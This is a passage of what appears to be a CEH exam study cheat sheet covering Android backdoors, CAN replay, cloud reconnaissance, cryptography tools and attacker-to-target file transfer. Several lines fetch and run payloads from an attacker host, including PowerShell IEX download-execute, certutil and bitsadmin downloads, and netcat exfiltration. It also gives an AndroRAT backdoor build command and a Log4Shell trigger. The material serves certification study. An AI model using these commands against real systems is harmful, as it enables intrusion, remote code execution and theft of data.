| **AndroRAT** | Build malicious APK backdoor for Android | Build: `python3 androRAT.py --build -i [IP] -p 4444 -o payload.apk`; Listen: `python3 androRAT.py --shell -i 0.0.0.0 -p 4444` |

### ADB Default Port
- **TCP 5555** — wireless ADB daemon

### AndroRAT Interpreter Commands

| Command | Output |
|---|---|
| `deviceInfo` | Device model, OS, IMEI |
| `getSMS inbox` | All SMS messages |
| `getMACAddress` | Wi-Fi MAC address |
| `getLocation` | GPS coordinates |
| `getContacts` | Contact list |
| `help` | All commands |
| `exit` | End session |

### PhoneSploit-Pro Menu Numbers

| Option | Action |
|---|---|
| 1 | Connect device (ADB port 5555) |
| 6 | Take screenshot |
| 8 | Download file from device |
| 10 | Launch app (by package name) |
| 13 | List installed apps |
| 14 | Device shell |
| 23 | Open URL on device |
| 27 | Get device info |

### ADB File Management Commands

```bash
# Connect
adb connect [IP]:5555
adb devices                                   # verify connection

# File access
adb shell ls /sdcard/Download/                # list Downloads folder
adb shell ls /sdcard/Downloads/               # alternate spelling
adb shell cat /sdcard/Download/[filename]     # read file content
adb pull /sdcard/Download/[file] ./           # copy to local machine
adb shell rm /sdcard/Download/[file]          # delete file from device

# Shell interaction
adb shell                                     # interactive shell
adb shell input keyevent [code]               # send keycode
```

### APK Permission Analysis

```bash
# Method 1: apktool decompile + grep (primary)
apktool d AntiMalwarescanner.apk -o /tmp/apk/
grep -i "READ_CALL_LOG" /tmp/apk/AndroidManifest.xml
grep -i "READ_SMS\|RECORD_AUDIO\|READ_CONTACTS" /tmp/apk/AndroidManifest.xml

# Method 2: aapt (quick permission dump without full decompile)
aapt dump permissions AntiMalwarescanner.apk
aapt dump permissions AntiMalwarescanner.apk | grep -i call

# Method 3: SISIK.hu — online APK analyzer (no install required)
# https://sisik.eu/apk-tool
# Upload APK → view full permissions list → look for READ_CALL_LOG

# Dangerous permissions to check for:
# READ_CALL_LOG, WRITE_CALL_LOG
# READ_SMS, SEND_SMS
# RECORD_AUDIO
# ACCESS_FINE_LOCATION
# READ_CONTACTS
```

### Android KEYCODE Reference (Around KEYCODE_75)

| Code | Key Name | Notes |
|---|---|---|
| 73 | KEYCODE_BACKSLASH | `\` key |
| 74 | KEYCODE_SEMICOLON | `;` key |
| **75** | **KEYCODE_APOSTROPHE** | `'` key — **10 chars = APOSTROPHE** |
| 76 | KEYCODE_GRAVE | `` ` `` key |
| 77 | KEYCODE_AT | `@` key |

> **CEH Skill Check:** KEYCODE-75 = **APOSTROPHE** (10 uppercase letters). PhoneSploit → Send Keycode menu → press 'p' for next page to find the entry.

---

## 17. IoT / OT HACKING (Module 18)

| Tool | When to Use | Key Command |
|---|---|---|
| **Shodan** | Find exposed IoT devices by port/protocol | `port:1883` (MQTT); `port:502` (Modbus); `"Schneider Electric"` (ICS SCADA) |
| **Wireshark** | Analyze MQTT/Modbus/OT protocol traffic | MQTT: filter `mqtt` → PUBLISH → Topic field; Modbus: filter `modbus` → FC codes; Follow TCP Stream for alert text |
| **cansniffer** | Sniff CAN bus traffic on automotive network | `cansniffer -c vcan0` |
| **candump** | Log CAN bus traffic to file for replay | `candump -l vcan0` → creates `candump-[date].log` |
| **canplayer** | Replay CAN log file — replay attack | `canplayer -I candump-[date].log` |
| **ICSim** | Simulate automotive CAN dashboard + controller | `./icsim vcan0` (dashboard); `./controls vcan0` (keyboard input) |

### IoT Protocol Port Reference

| Protocol | Port | Domain |
|---|---|---|
| MQTT | TCP **1883** (plain) / 8883 (TLS) | IoT M2M messaging |
| Modbus | TCP **502** | ICS/SCADA PLCs |
| CoAP | UDP 5683 | Constrained IoT |
| CAN | Bus (no IP) | Automotive ECU |

### Virtual CAN Setup (One-Time)
```bash
sudo modprobe can
sudo modprobe vcan
sudo ip link add dev vcan0 type vcan
sudo ip link set up vcan0
```

### CAN Replay Attack Workflow
```bash
# 1. Capture traffic
candump -l vcan0
# 2. Perform vehicle actions (accelerate, turn, lock doors)
# 3. Stop capture (Ctrl+C)
# 4. Execute replay attack
canplayer -I candump-[date].log
# IC Simulator replays all actions
```

---

## 18. CLOUD HACKING (Module 19)

| Tool | When to Use | Key Command |
|---|---|---|
| **AADInternals** | Azure AD reconnaissance — no auth required | `Invoke-AADIntReconAsOutsider -DomainName target.com \| Format-Table` |
| **AWS CLI** | Interact with AWS services — S3, IAM, EC2 | `aws configure` → `aws s3 ls s3://[bucket]` |
| **Trivy** | Scan Docker images for CVEs and misconfigs | `trivy image [image:tag]` |

### AADInternals PowerShell Commands

| Command | Purpose | Auth |
|---|---|---|
| `Invoke-AADIntReconAsOutsider -DomainName X` | Tenant info — DNS, MX, SPF, DKIM, domains | None |
| `Invoke-AADIntUserEnumerationAsOutsider -UserName X` | Check if user exists → **Exists: True/False** | None |
| `Get-AADIntLoginInformation -Domain X` | Login config | None |
| `Get-AADIntTenantID -Domain X` | Tenant GUID | None |
| `Get-AADIntTenantDomains -Domain X` | All domains in tenant | None |

### AWS S3 Commands

| Command | Purpose |
|---|---|
| `aws s3 ls s3://[bucket]` | **List contents** |
| `aws s3 mv file.txt s3://[bucket]` | Upload (removes local) |
| `aws s3 cp file.txt s3://[bucket]` | Upload (keeps local) |
| `aws s3 rm s3://[bucket]/file.txt` | Delete file |
| `aws s3 ls s3://[bucket] --no-sign-request` | Access public bucket, no creds |

### AWS IAM Commands

| Command | Purpose |
|---|---|
| `aws iam list-users` | List all IAM users |
| `aws iam list-user-policies --user-name X` | List inline policies on user |
| `aws iam list-attached-user-policies --user-name X` | List managed policies on user |
| `aws iam create-policy --policy-name X --policy-document file://X.json` | Create policy |
| `aws iam attach-user-policy --user-name X --policy-arn [ARN]` | Attach policy to user |
| `aws s3api list-buckets --query "Buckets[].Name"` | List all S3 bucket names |

### IAM Privilege Escalation — AdministratorAccess Policy
```json
{
  "Version": "2012-10-17",
  "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]
}
```

---

## 19. CRYPTOGRAPHY (Module 20)

| Tool | When to Use | Key Usage |
|---|---|---|
| **CyberChef** | Multi-layer hashing, encoding, cipher operations in browser | https://gchq.github.io/CyberChef → drag operations into Recipe → input file/text → Auto Bake |
| **CryptoForge** | File/text encryption with passphrase | Right-click file → Encrypt → passphrase → `.CFE` output |
| **BCTextEncoder** | Decode password-protected BCText-encoded files | File opens with "BCTextEncoder Utility" header text → launch BCTextEncoder → File → Open → enter password → Decode → reveals plaintext |
| **VeraCrypt** | Full disk / volume encryption on-the-fly | Create Volume → encrypted file container → AES → password → mount to drive letter |
| **Hashcat** | GPU-accelerated hash cracking | `hashcat -m 0 hashes.txt wordlist.txt` (MD5); `-m 1000` (NTLM); `-m 22000` (WPA-PBKDF2) |
| **John the Ripper** | CPU hash cracking | `john --wordlist=rockyou.txt hashes.txt` |
| **CrypTool 1.4** | Cryptanalysis — identify cipher algorithm from encrypted hex file | File → Open → Indiv. Procedures → Crypt/Decrypt → Symmetric → try AES-128; filename hints: "128" = key size, "encr" = encrypted, ".hex" = hex format |
| **Advanced Encryption Package (AEP)** | Decrypt `.aes` encrypted files (Windows) | E:\CEH-Tools\ → AEP.exe → File → Decrypt → select `.aes` file → enter password → file decrypts |
| **CryptoForge** | Decrypt `.CFE` encrypted files (right-click method) | Right-click `.CFE` file → CryptoForge → Decrypt → enter password → original file restored |
| **OpenSSL** | AES encrypt/decrypt from command line | `openssl enc -d -aes-256-cbc -in file.enc -out decrypted.txt -k "password"` |
| **base64** | Encode/decode Base64 data | `base64 -d encoded.txt` (decode); `base64 file.txt` (encode) |
| **certutil** | Windows MD5/SHA hash tool + Base64 decode | `certutil -hashfile file.txt MD5`; `certutil -decode encoded.b64 decoded.txt` |
| **md5sum** | Linux MD5 hash + batch file integrity check | `md5sum file.txt`; `md5sum -c FileHashes.txt` (batch verify — FAILED = tampered) |
| **VeraCrypt (CLI)** | Mount VeraCrypt volume from command line | `veracrypt --text --mount secret /mnt/vc --password test --pim 0 --keyfiles "" --protect-hidden no` |

### File Integrity Verification Workflow

```bash
# Linux (md5sum):
md5sum Archive/*                          # generate hashes for all files
cat FileHashes.txt                        # view stored original hashes
# Manually compare → mismatch = tampered
# Or automated:
md5sum -c FileHashes.txt                  # FAILED = tampered file

# Windows (certutil):
certutil -hashfile C:\path\to\file.pdf MD5
# Compare output against FileHashes.txt entry

# PowerShell:
Get-FileHash -Algorithm MD5 "C:\Archive\*" | Format-Table Hash, Path
```

### Decryption Tool Selection Guide

| File / Scenario | Tool | Password |
|---|---|---|
| **File starts with "BCTextEncoder..."** | **BCTextEncoder** → File → Open → Decode | User-provided |
| `.CFE` extension | CryptoForge → right-click → Decrypt | User-provided |
| `.aes` extension | Advanced Encryption Package (AEP.exe) | User-provided |
| AES-encrypted hex file | CrypTool 1.4 → Indiv. Procedures | N/A (cryptanalysis) |
| Base64 text | `base64 -d` or CyberChef | No password needed |
| OpenSSL AES-CBC | `openssl enc -d -aes-256-cbc -in file -k pass` | User-provided |
| VeraCrypt volume | VeraCrypt GUI or CLI | User-provided |

### Hash Size Quick Reference

| Algorithm | Output | Hex Chars |
|---|---|---|
| **MD5** | 128-bit | **32** |
| **SHA-1** | 160-bit | **40** |
| **SHA-256** | 256-bit | **64** |
| **SHA-512** | 512-bit | **128** |
| CRC32 | 32-bit | 8 (not cryptographic) |

### Encryption Algorithm Quick Reference

| Algorithm | Type | Key | Block | Status |
|---|---|---|---|---|
| **AES** | Symmetric | 128/192/256-bit | **128-bit** | ✅ Secure |
| **DES** | Symmetric | 56-bit | 64-bit | ❌ Broken |
| **3DES** | Symmetric | 112/168-bit | 64-bit | ❌ Deprecated |
| **RSA** | Asymmetric | 1024–4096-bit | N/A | ✅ (2048+ min) |
| **ECC** | Asymmetric | 160–521-bit | N/A | ✅ Secure |

### CyberChef Key Controls

| Control | Action |
|---|---|
| Auto Bake | Auto-recalculate on any change |
| **Set Breakpoint** | **Pauses execution before** that operation |
| Disable Operation | Skip operation without removing |

---

## 🔄 FILE TRANSFER METHODS (Attacker ↔ Target)

> **Lab context:** EH Workstation-1 = Parrot Linux (attacker), EH Workstation-2 = Windows 11 (target). Files often need to move between them, or from attacker to a compromised Linux/Windows server.

### Method 1 — Python HTTP Server (Most Common in CEH Labs)

```bash
# On ATTACKER (Parrot Linux) — host the file:
cd /directory/containing/file/
python3 -m http.server 8000
# Files at: http://[attacker_IP]:8000/filename

# On TARGET (Windows) — pull the file:
# Browser: navigate to http://[attacker_IP]:8000/payload.exe
# OR PowerShell:
Invoke-WebRequest -Uri "http://[attacker_IP]:8000/payload.exe" -OutFile "C:\payload.exe"
# OR certutil:
certutil -urlcache -split -f "http://[attacker_IP]:8000/payload.exe" C:\payload.exe
# OR BITSAdmin:
bitsadmin /transfer job http://[attacker_IP]:8000/payload.exe C:\payload.exe

# On TARGET (Linux) — pull the file:
wget http://[attacker_IP]:8000/payload.sh
curl -O http://[attacker_IP]:8000/payload.sh
```

### Method 2 — SMB Share (Windows ↔ Linux)

```bash
# On ATTACKER (Linux) — create SMB share with impacket:
impacket-smbserver share /tmp/share/ -smb2support
# Or with credentials:
impacket-smbserver share /tmp/share/ -smb2support -username user -password pass

# On TARGET (Windows) — copy from SMB share:
copy \\[attacker_IP]\share\payload.exe C:\payload.exe
# Or map as drive:
net use Z: \\[attacker_IP]\share
copy Z:\payload.exe C:\payload.exe
```

### Method 3 — SCP / SFTP (Linux ↔ Linux)

```bash
# Push file TO remote:
scp payload.sh user@[target_IP]:/tmp/payload.sh

# Pull file FROM remote:
scp user@[target_IP]:/etc/passwd /tmp/passwd_copy

# SFTP interactive:
sftp user@[target_IP]
sftp> put payload.sh /tmp/
sftp> get /etc/shadow
```

### Method 4 — Netcat File Transfer

```bash
# On RECEIVER (start listener first):
nc -lvp 4444 > received_file.txt

# On SENDER (push file):
nc [receiver_IP] 4444 < file_to_send.txt

# Windows (use ncat if nc not available):
ncat -lvp 4444 > C:\received.txt          # receiver
ncat [IP] 4444 < C:\file_to_send.txt      # sender
```

### Method 5 — Meterpreter Upload / Download

```bash
# Inside active Meterpreter session:
meterpreter > upload /local/path/payload.exe C:\\Windows\\Temp\\payload.exe
meterpreter > download C:\\Users\\Admin\\Documents\\secret.txt /tmp/secret.txt

# Upload to current directory on target:
meterpreter > upload payload.exe
```

### Method 6 — Base64 Encode → Paste → Decode (No Network)

```bash
# On SOURCE machine — encode file to Base64 text:
base64 payload.exe > payload.b64
cat payload.b64        # copy the text output

# On DESTINATION — paste and decode:
echo "[paste_base64_here]" | base64 -d > payload.exe
# OR:
base64 -d payload.b64 > payload.exe

# Windows decode:
certutil -decode payload.b64 payload.exe
```

### Method 7 — PowerShell Download (Windows Targets)

```powershell
# Download and execute:
powershell -c "Invoke-WebRequest -Uri 'http://[IP]:8000/payload.exe' -OutFile 'C:\p.exe'; Start-Process 'C:\p.exe'"

# DownloadFile method:
(New-Object System.Net.WebClient).DownloadFile('http://[IP]:8000/payload.exe','C:\payload.exe')

# Bypass execution policy + download + run:
powershell -ExecutionPolicy Bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://[IP]:8000/script.ps1')"
```

### Method 8 — FTP (Windows Built-in)

```cmd
# Interactive FTP:
ftp [attacker_IP]
# login, then:
get payload.exe
put exfil.txt
bye

# Non-interactive (script file):
echo open [IP] > ftp_cmds.txt
echo user ftpuser password >> ftp_cmds.txt
echo binary >> ftp_cmds.txt
echo get payload.exe >> ftp_cmds.txt
echo bye >> ftp_cmds.txt
ftp -s:ftp_cmds.txt
```

### Method 9 — ADB Push / Pull (Attacker ↔ Android Device)

```bash
adb push /local/file.apk /sdcard/Download/file.apk    # attacker → Android
adb pull /sdcard/Download/file.txt /local/file.txt     # Android → attacker
```

### Quick Decision Guide

| Scenario | Best Method |
|---|---|
| Attacker (Linux) → Windows target (HTTP) | Python HTTP Server → `certutil` or PowerShell on target |
| Attacker (Linux) → Windows target (SMB) | `impacket-smbserver` → `copy \\share\file` on target |
| Attacker (Linux) → Linux target | `scp` / `wget` / `curl` |
| Post-exploitation (Meterpreter active) | `upload` / `download` meterpreter commands |
| Air-gapped / no direct network | Base64 encode → paste → decode |
| Windows → Windows (no tools) | SMB share, FTP, PowerShell WebClient |
| Attacker ↔ Android device | `adb push` / `adb pull` |
| Exfil file FROM target TO attacker | Netcat listener on attacker → send from target |

---

## 🔑 Critical Numbers & IDs to Memorize

| Protocol / Service | Port |
|---|---|
| FTP | 21 |
| SSH / SFTP | 22 |
| Telnet | 23 |
| SMTP | 25 / 587 |
| DNS | 53 |
| HTTP | 80 |
| HTTPS / SSL | 443 |
| SMB / NetBIOS | 445 / 137-139 |
| LDAP | 389 |
| LDAPS | 636 |
| SNMP | 161/162 (UDP) |
| RDP | 3389 |
| MySQL | 3306 |
| MSSQL | 1433 |
| ADB (Android) | **5555** |
| MQTT (plain) | **1883** |
| MQTT (TLS) | 8883 |
| Modbus | **502** |
| WPA2 crack (Aircrack-ng) | N/A (offline from .cap) |
| Metasploit default listener | 4444 |
| Burp Suite proxy | 8080 |
| Caido proxy | 8080 |
| Cowrie honeypot | 2222 (redirected from 22) |
| SNORT (rules path) | C:\Snort\rules |

---

## 🏁 CEH "Most Important" Distinctions (Exam Traps)

| Question Type | Answer |
|---|---|
| Symmetric = | **1 key** (same for encrypt + decrypt) |
| Asymmetric = | **2 keys** (public encrypt, private decrypt) |
| AES block size | **128-bit** (regardless of 128/192/256 key size) |
| WPA2 encryption | **AES-CCMP** (not TKIP — that's WPA) |
| SNMP community string (read) | **public** |
| SNMP community string (read/write) | **private** |
| Rogue AP vs Evil Twin | Rogue = **inside** network; Evil Twin = **mimics SSID** from outside |
| IDS vs IPS | IDS = **alert only** (passive); IPS = **block** (active) |
| Snort passive mode | Packet logger / sniffer |
| Snort active mode | NIPS (inline, blocks) |
| macof attack effect | CAM table overflow → switch acts like hub → passive sniffing works |
| Yersinia DHCP attack | Starvation (exhausts IP pool) |
| LOIC source IP | Does **NOT** spoof source IP |
| Hydra `-L` vs `-l` | `-L` = **list file**; `-l` = single value |
| sqlmap `--dbs` | Enumerate **all databases** |
| sqlmap `--os-shell` | OS shell via **xp_cmdshell** (MSSQL) |
| Burp Cluster Bomb | **All combos** of multiple payload lists |
| ZAP Spider vs Active Scan | Spider = discovery (passive map); Active = attack payloads |
| Base64 = | **Encoding** (NOT encryption — no key needed) |
| Steganography vs Cryptography | Stego = hides **existence**; Crypto = hides **content** |
| Birthday attack targets | Hash **collision** probability |
| Rainbow table attack on | **Precomputed** hash-to-plaintext databases |
| CWE-89 | SQL Injection |
| WASC-19 | SQL Injection |
| MQTT default port | **TCP 1883** |
| CAN virtual interface | **vcan0** |
| candump replay tool | **canplayer** |
| Wireshark 802.11 protocol filter | `wlan` or `802.11` |
| AES default in VeraCrypt | Yes — **AES 128-bit block** |
| CryptoForge encrypted extension | **.CFE** |
| CyberChef breakpoint action | **Pauses execution before** that operation |
| HTTPS port | **443** |
| Self-signed cert warning | "Warning: Potential Security Risk Ahead" |
| Best SQLi defense | **Prepared statements / parameterized queries** |
| Best wireless defense vs dict attack | **WPA3** or long random PSK |
| WPS vulnerability | 8-digit PIN crackable in **~11,000 guesses** (Reaver) |
| Hidden SSID security | **None** — visible in probe frames |
| 802.11w (MFP) protects against | **Deauthentication / Disassociation attacks** |
| AADInternals user enumeration result | **Exists: True** |
| Trivy ubuntu scan | **0 vulnerabilities** |
| Trivy nginx:1.19.6 | **401 vulnerabilities** |
| **NTLM hash cracking (John)** | `--format=NT` flag required; `--show` to display results |
| **NTLM hash field in dump** | 4th colon-separated field (`user:RID:LM:NT:::`) — crack the NT hash |
| **Empty LM hash** | `aad3b435b51404eeaad3b435b51404ee` = LM disabled, ignore it |
| **SNOW tool** | Whitespace steganography for **text files** — hides in trailing spaces/tabs |
| **OpenStego** | **Image** steganography (BMP/JPG) — LSB technique |
| **Covert_TCP** | Hides 1 byte per packet in **IP Identification field** — reconstruct by reading IP IDs as ASCII |
| **PEview "File pos"** | Raw **file offset** (hex column 1) — NOT the RVA/Virtual Address |
| **RegShot** | Registry **snapshot comparison** tool (before/after malware run) |
| **`sc qc` service type 1** | = `kernel` (kernel-mode driver) |
| **DHCP Transaction ID in Wireshark** | Filter `bootp` → expand Bootstrap Protocol → **Transaction ID** field |
| **Yersinia DHCP starvation** | F2 (DHCP) → x → option 1; floods fake DISCOVER packets with spoofed MACs |
| **DoS = 1 attacker IP** | DDoS = **multiple** source IPs all hitting same victim; Statistics → Endpoints to count |
| **`lbd` tool** | Load Balancer Detector — detects DNS-based + HTTP-based LB; `lbd eccouncil.org` → cloudflare |
| **Hydra http-post-form syntax** | `"path:^USER^=field&^PASS^=field:FailString"` — 3 colon fields, `^USER^`/`^PASS^` are placeholders |
| **DVWA command injection operators** | `&&` and `\|` work on both Windows/Linux; `;` Linux only |
| **`net user` in DVWA** | Lists all local Windows accounts; exclude Admin + Guest for count |
| **KEYCODE_75** | = **APOSTROPHE** (10 uppercase letters) — Android KeyEvent |
| **apktool** | Decompile APK → readable `AndroidManifest.xml` → grep for permissions |
| **aapt** | Quick permission dump without full decompile: `aapt dump permissions app.apk` |
| **MQTT Publish msgtype** | Type 3 = PUBLISH; filter `mqtt.msgtype == 3` to isolate messages carrying Topic |
| **Modbus Wireshark filter** | `modbus` (port 502); FC 0x80+ = exception/error codes |
| **MD5 verification (Windows)** | `certutil -hashfile [file] MD5` — compare against FileHashes.txt |
| **MD5 batch verify (Linux)** | `md5sum -c FileHashes.txt` — FAILED = tampered file |
| **AEP extension** | Advanced Encryption Package = `.aes` encrypted file extension |
| **CryptoForge extension** | `.CFE` = CryptoForge encrypted; `.CFD` = encrypted text/message |
| **CrypTool 128-bit hint** | Filename `*-128-*` = 128-bit key → try AES-128 (Rijndael) first |
| **VeraCrypt CLI password** | `--pim 0` = no special PIM; `--keyfiles ""` = no keyfile; required for unattended mount |
| **base64 = encoding only** | No key, no security — `base64 -d` decodes without password |
| **Wireshark Expert Info severity** | Error=Red, **Warning=Yellow** (DoS flood), Note=Cyan, Chat=Grey |
| **NFS privesc prerequisite** | Export must have `no_root_squash`; `showmount -e [IP]` reveals it |
| **`./bash -p`** | `-p` flag = preserve SUID UID; without it bash 4+ drops root privileges |
| **BinText vs PEview** | BinText = text string search (raw scan); PEview = PE structure parser (import directory). Both can yield File Pos for KERNEL32.dll |
| **Clickjacking test** | `curl -I http://target` → missing `X-Frame-Options` header = vulnerable (Yes); present = not vulnerable (No) |
| **WPScan brute force flags** | `-U` = username; `-P` = password wordlist. Prefer WPScan over Hydra for WordPress (handles nonce/XML-RPC automatically) |
| **CVE-2021-44228 (Log4Shell)** | Apache Log4j 2.x < 2.15.0; CVSS 10.0; trigger: `${jndi:ldap://attacker/x}` in any logged input → RCE |
| **BCTextEncoder identifier** | File opens with "BCTextEncoder Utility vX.X.X.X" header → tool = BCTextEncoder (NOT CryptoForge) |
| **SISIK.hu** | Online APK analyzer — upload APK → instant permissions list; alternative to `apktool` when no CLI available |
| **nmap -sC** | Shorthand for `--script=default` — runs entire default NSE script set; reveals NetBIOS name, FQDN, DNS name, SMB info all at once |
| **nmap --script=*user*** | Wildcard NSE — runs all scripts with "user" in name; quick LDAP/SMB user enumeration without knowing exact script names |
